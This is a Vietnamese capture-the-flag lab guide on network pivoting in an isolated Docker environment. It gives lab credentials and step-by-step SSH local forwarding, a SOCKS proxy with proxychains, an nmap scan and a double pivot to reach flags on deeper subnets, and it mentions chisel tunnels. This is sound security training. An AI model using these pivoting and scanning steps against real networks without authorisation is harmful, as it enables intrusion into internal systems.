# Lab — Pivoting

<div class="muc-tieu">

**Lab này gồm:** một máy `attacker` và ba máy đích nằm trên **3 mạng tách biệt**. Bạn chỉ thấy mạng ngoài cùng và phải pivot qua từng lớp để tới mạng sâu nhất.

**Đi kèm chủ đề:** [Pivoting](/pivoting/)

</div>

## Sơ đồ

```
                 DMZ (10.77.10.0/24)   nội bộ (10.77.20.0/24)   sâu (10.77.30.0/24)
attacker ─────── jump ──────────────── web ──────────────────── db
10.77.10.5       .10 / .20 (2 card)    .20 / .20 (2 card)       .30
(bạn ở đây)      dev / dev123          ops / ops456
```

- `attacker` chỉ nối mạng **DMZ** → chỉ thấy `jump`.
- `jump` nối DMZ + nội bộ → cầu nối tới `web`.
- `web` nối nội bộ + sâu → cầu nối tới `db`.
- Cả ba mạng đặt `internal: true` nên **không ra internet**.

| Flag | Ở đâu | Kỹ thuật cần dùng |
| --- | --- | --- |
| `RTA{local_forward_toi_loopback}` | trang quản trị loopback của `jump` (cổng 8080) | SSH `-L` |
| `RTA{socks_mo_ca_mang_noi_bo}` | web nội bộ `10.77.20.20:80` | SOCKS `-D` + proxychains |
| `RTA{hai_lan_pivot_toi_mang_sau}` | db `10.77.30.30:9000` | double pivot |

## Khởi động

```powershell
cd labs/pivot
docker compose up -d
docker compose ps
```

Vào máy tấn công (đã cài sẵn `ssh`, `proxychains4`, `nmap`, `curl`, và `chisel` trong `/root/tools/`):

```powershell
docker exec -it rta-pivot-attacker-1 bash
```

## Nhiệm vụ

Các bước đã trình bày chi tiết trong chủ đề. Tóm tắt lệnh để bạn thử nhanh (gõ *trong* container attacker):

```bash
O='-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null'

# Flag 1 — local forward tới loopback của jump
ssh $O -f -N -L 8888:127.0.0.1:8080 dev@10.77.10.10      # mật khẩu dev123
curl http://127.0.0.1:8888/

# Flag 2 — SOCKS động qua jump, quét rồi truy cập web nội bộ
ssh $O -f -N -D 1080 dev@10.77.10.10
proxychains4 -q nmap -sT -Pn -n -p22,80 10.77.20.20
proxychains4 -q curl http://10.77.20.20/

# Flag 3 — double pivot: qua SOCKS, SSH vào web, forward tiếp tới db
proxychains4 -q ssh $O -f -N -L 9000:10.77.30.30:9000 ops@10.77.20.20   # mật khẩu ops456
curl http://127.0.0.1:9000/
```

::: tip Thử thêm với Chisel
Flag 2 cũng làm được bằng Chisel thay cho `ssh -D`, để tập tình huống "máy pivot không có SSH cho bạn dùng". Xem [bài Chisel/Ligolo](/pivoting/chisel-ligolo#thu-tren-lab). `chisel` có sẵn trong `/root/tools/chisel` của attacker.
:::

## Mẹo đọc hiểu

Mỗi khi lấy được một flag, hãy *vẽ đường đi của gói tin* (dù chỉ bằng chữ): từ `curl` của bạn, qua những máy nào, tới đích nào. Hiểu được đường đi quan trọng hơn nhớ lệnh. Trang [Mô hình mạng](/pivoting/mo-hinh) hướng dẫn cách đọc `ip -br a` / `ip route` trên mỗi máy pivot để tự tìm ra lớp mạng tiếp theo.

## Dọn dẹp

```powershell
docker compose down
```

## Kiểm chứng (dành cho người dựng lab)

Cả ba flag đã được lấy thành công từ container attacker, bằng cả `ssh -L/-D` lẫn chisel reverse. Nếu mạng có vẻ không thông, dựng lại:

```powershell
docker compose down
docker compose up -d --build --force-recreate
```

→ Làm xong, ra [HTB Funnel rồi Dante](/luyen-tap/may-theo-chu-de#pivoting).
